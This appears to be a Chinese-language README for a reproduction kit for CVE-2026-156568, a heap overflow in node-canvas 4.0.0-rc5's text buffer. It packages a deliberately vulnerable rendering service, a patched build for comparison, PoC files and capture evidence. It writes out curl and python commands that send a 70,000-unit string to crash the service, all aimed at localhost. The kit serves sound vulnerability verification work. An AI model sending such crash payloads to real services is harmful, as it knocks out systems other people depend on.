# node-canvas 4.0.0-rc5 —— 复现镜像 + CVE-2026-156568 复现交付

本目录是交付根目录：一个 node-canvas **4.0.0-rc5** 复现镜像（`role=repro`，内含一个基于 node-canvas 的
HTTP 文本渲染服务，并附带同镜像内的修复版对照构建），以及 **CVE-2026-156568**
（Context2d UTF-16 文本缓冲区堆溢出，CWE-122，CVSS 8.6）的 PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-156568.md`
- PoC：`poc/cve-2026-156568.py`；证据：`evidence/CVE-2026-156568.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展检索：`docs/CVE-2026-156568-nvd-candidates.md`（命中 262、候选 261、已选 0，未扩张）

## 镜像

- 交付镜像 tag：`node-canvas:4.0.0-rc5`（本地命名空间，导入后可自发现）
- digest：`sha256:c753aacbfad3282908730a5dc5bfb7bde4e607a3ed0ec21037b14f6b3db4539a`
- 交付 tar：项目根 `node-canvas_4.0.0-rc5.tar`（sha256 / 字节数见 `MANIFEST.json` 的
  `image.tar_sha256` / `image.tar_bytes`：`e4a8d6c6256bc7078053ee08edb4176e6459351e77a204fbe2dd1981821a7fe9` / `260528640`）
- 构建内容（构建文件归档在兄弟目录 `node-canvas_4.0.0-rc5_build/`，不在交付目录内）：
  - 基础镜像 `docker.1ms.run/library/node:22-bookworm-slim`（Node.js v22.24.0）
  - 系统包：`fontconfig`、`fonts-dejavu-core`（仅用于字体渲染）
  - **漏洞版 `/app`**：`npm install canvas@4.0.0-rc5`（npm 源，含 Linux x64 预编译原生模块
    `canvas-linux-x64-gnu@4.0.0-rc5`；`canvas.node` sha256
    `f3962086c25200b8b4bbd64a559e786c4a8cfba3778479846048ddc1bb85818e`，5,891,776 字节）
    + `/app/server.js`（HTTP 文本渲染服务，默认监听 3000）
  - **修复版对照 `/opt/fixed`**：GitHub `Automattic/node-canvas` 源码修复提交
    `800a7c1de34abeb1bb1f31a4b0b82a4b3368a6c4`（2026-12-14，"use 16 bit (not 8 bit) length of reused
    ctx text buffer"），构建期用 `zig 0.16.0` `zig build -Doptimize=ReleaseFast` 从源码编译
    （`canvas.node` sha256 `b1406e866cf1786cb9d93361b1251038456959dd6b0a290e6c0e067c2f887c96`，6,169,376 字节）
    + 同一份 `server.js`（默认不启动，需显式运行 `node /opt/fixed/server.js`，默认端口 3001）
  - 未包含：npm 包内除 `canvas` 外的开发依赖；上游测试套件

## 导入镜像

```bash
docker load -i node-canvas_4.0.0-rc5.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'node-canvas:4\.0\.0-rc5$' | head -1)
echo "$IMG"                       # 导入后的本地镜像名
sha256sum node-canvas_4.0.0-rc5.tar   # 与 MANIFEST.json 的 image.tar_sha256 / tar_bytes 对照
```

## 启动

```bash
# 漏洞版（默认 CMD；容器 3000 -> 宿主 18100）
docker run -d --name canvas-vuln -p 127.0.0.1:18100:3000 "$IMG"
# 修复版对照（同镜像，显式运行 /opt/fixed/server.js；容器 3001 -> 宿主 18101）
docker run -d --name canvas-fixed -p 127.0.0.1:18101:3001 \
  -e PORT=3001 -e APP_LABEL=fixed -e BUILD_ID=fixed-800a7c1 \
  "$IMG" node /opt/fixed/server.js

# 等就绪（不到 1 秒；轮询即可）
for i in $(seq 1 20); do curl -sS --noproxy '*' -m 2 http://127.0.0.1:18100/health && break; sleep 0.5; done; echo
curl -sS --noproxy '*' http://127.0.0.1:18101/health; echo
```

- 漏洞版 `/health` 返回：`{"ok":true,"label":"vuln","build":"vuln-npm-4.0.0-rc5","pid":1,"node":"v22.24.0","canvas_version":"4.0.0-rc5","cairo_version":"1.18.4","freetype_version":"2.14.1"}`
- 修复版对照 `/health` 返回 `"label":"fixed","build":"fixed-800a7c1"`，其余版本字段相同
  （修复提交未改 `package.json` 版本号，故用 `BUILD_ID` 区分）。
- 服务接口（`/app/server.js`）：
  - `GET /health` → 200 JSON
  - `POST /render-text`，body `{"text":"...","mode":"fillText|strokeText|measureText"}` →
    `fillText`/`strokeText` 返回 `.png`（`image/png`），`measureText` 返回 `{"width":...}`；
    请求头 `X-Repro-Nonce` 会回显在响应头和 JSON 中，每次请求在 stdout 打 `[render] start/done nonce=… units=…`。
  - 无认证；`text` 长度以 JS 字符串 `length` 计，即 UTF-16 code unit 数。
- 说明：触发请求（>65535 code units）会**杀死整个 node 进程**，容器随之退出（ExitCode=139）；
  继续实验前请重新 `docker run` 一个 `canvas-vuln`。
- **安全提示**：服务无认证且会因超长文本崩溃，镜像只用于本地复现；不要发布到公网或不可信网络，
  端口建议只绑定 `127.0.0.1`。

## 一键验证

```bash
# 对照：小字符串正常渲染（200 + PNG）
curl -sS --noproxy '*' -o /tmp/small.png -w 'small fillText -> %{http_code}\n' \
  -X POST http://127.0.0.1:18100/render-text -H 'Content-Type: application/json' \
  -d '{"text":"Hello node-canvas","mode":"fillText"}'
# 对照：65535 code units（缓冲区容量内）仍正常
python3 -c 'import json;print(json.dumps({"text":"A"*65535,"mode":"fillText"}))' > /tmp/b.json
curl -sS --noproxy '*' -o /tmp/b.png -w '65535 units -> %{http_code}\n' \
  -X POST http://127.0.0.1:18100/render-text -H 'Content-Type: application/json' --data-binary @/tmp/b.json
# 触发：70000 code units -> 连接被关闭、无响应、进程退出（容器 ExitCode=139）
python3 -c 'import json;print(json.dumps({"text":"A"*70000,"mode":"fillText"}))' > /tmp/t.json
curl -sS --noproxy '*' -m 20 -o /dev/null -w 'trigger -> %{http_code}\n' \
  -X POST http://127.0.0.1:18100/render-text -H 'Content-Type: application/json' --data-binary @/tmp/t.json
docker inspect canvas-vuln --format 'ExitCode={{.State.ExitCode}} OOM={{.State.OOMKilled}}'
docker logs canvas-vuln 2>&1 | tail -3
# 修复版对照：同一 70000 字符串三方法都 200（需要 canvas-fixed 容器在跑）
python3 -c 'import json;print(json.dumps({"text":"A"*70000,"mode":"fillText"}))' > /tmp/t.json
curl -sS --noproxy '*' -o /tmp/f.png -w 'fixed fillText -> %{http_code}\n' \
  -X POST http://127.0.0.1:18101/render-text -H 'Content-Type: application/json' --data-binary @/tmp/t.json
```

预期：`small fillText -> 200`；`65535 units -> 200`；`trigger -> 000`（连接中断）；
`ExitCode=139 OOM=false`，日志末尾 `start ... units=70000` 且 stderr 有 `malloc(): corrupted top size`；
修复版 `fixed fillText -> 200`。

## 严格判定（抓包 + nonce 绑定）

```bash
# 先保证 canvas-vuln 是刚起的健康实例、canvas-fixed 在跑
FIXED_TARGET=http://127.0.0.1:18101 \
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-156568.py \
  --target http://127.0.0.1:18100 --cve CVE-2026-156568 \
  --capture-filter "tcp port 18100 or tcp port 18101" --iface lo \
  --update-manifest --project .
# 末行：REPRO_VERIFY: PASS
```

也可手工跑 PoC：`REPRO_NONCE=manual python3 poc/cve-2026-156568.py --target http://127.0.0.1:18100 --fixed-target http://127.0.0.1:18101`
（`--mode strokeText|measureText` 可切换触发方法；每次触发都会杀死漏洞版容器）。
复验已归档 PCAP 时注意：`repro-verify.sh` 会重新运行 PoC，需要重新创建一个健康的 `canvas-vuln` 容器。

## 目录

- `poc/cve-2026-156568.py` —— 对照 5 项（健康/小字符串 PNG/measureText/65535 边界/修复版 4 项）+ 触发 + 触发后死亡检查
- `evidence/CVE-2026-156568.pcap` —— 134 帧抓包（本次 PoC 运行，含 nonce）；`SHA256SUMS`、`MAP.tsv`
- `REPORT-CVE-2026-156568.md` —— 结论、环境、步骤、逐流证据、对照表、边界
- `docs/CVE-2026-156568-nvd-candidates.md` —— 扩展检索候选（262 命中 / 261 候选 / 0 已选，未扩张）
- `MANIFEST.json` —— 交付契约

## STATUS

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-156568 | PASS | 134 | evidence/CVE-2026-156568.pcap | poc/cve-2026-156568.py | REPORT-CVE-2026-156568.md | node-canvas 4.0.0-rc5 service: 70000 UTF-16 code units via fillText killed the healthy node process (pre /health pid=1 200 -> connection closed without response -> /health connection refused); controls: small text PNG 200, 65535 units PNG 200; fixed build (commit 800a7c1) handled the same 70000-unit string in fillText/strokeText/measureText with HTTP 200 and stayed alive. |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
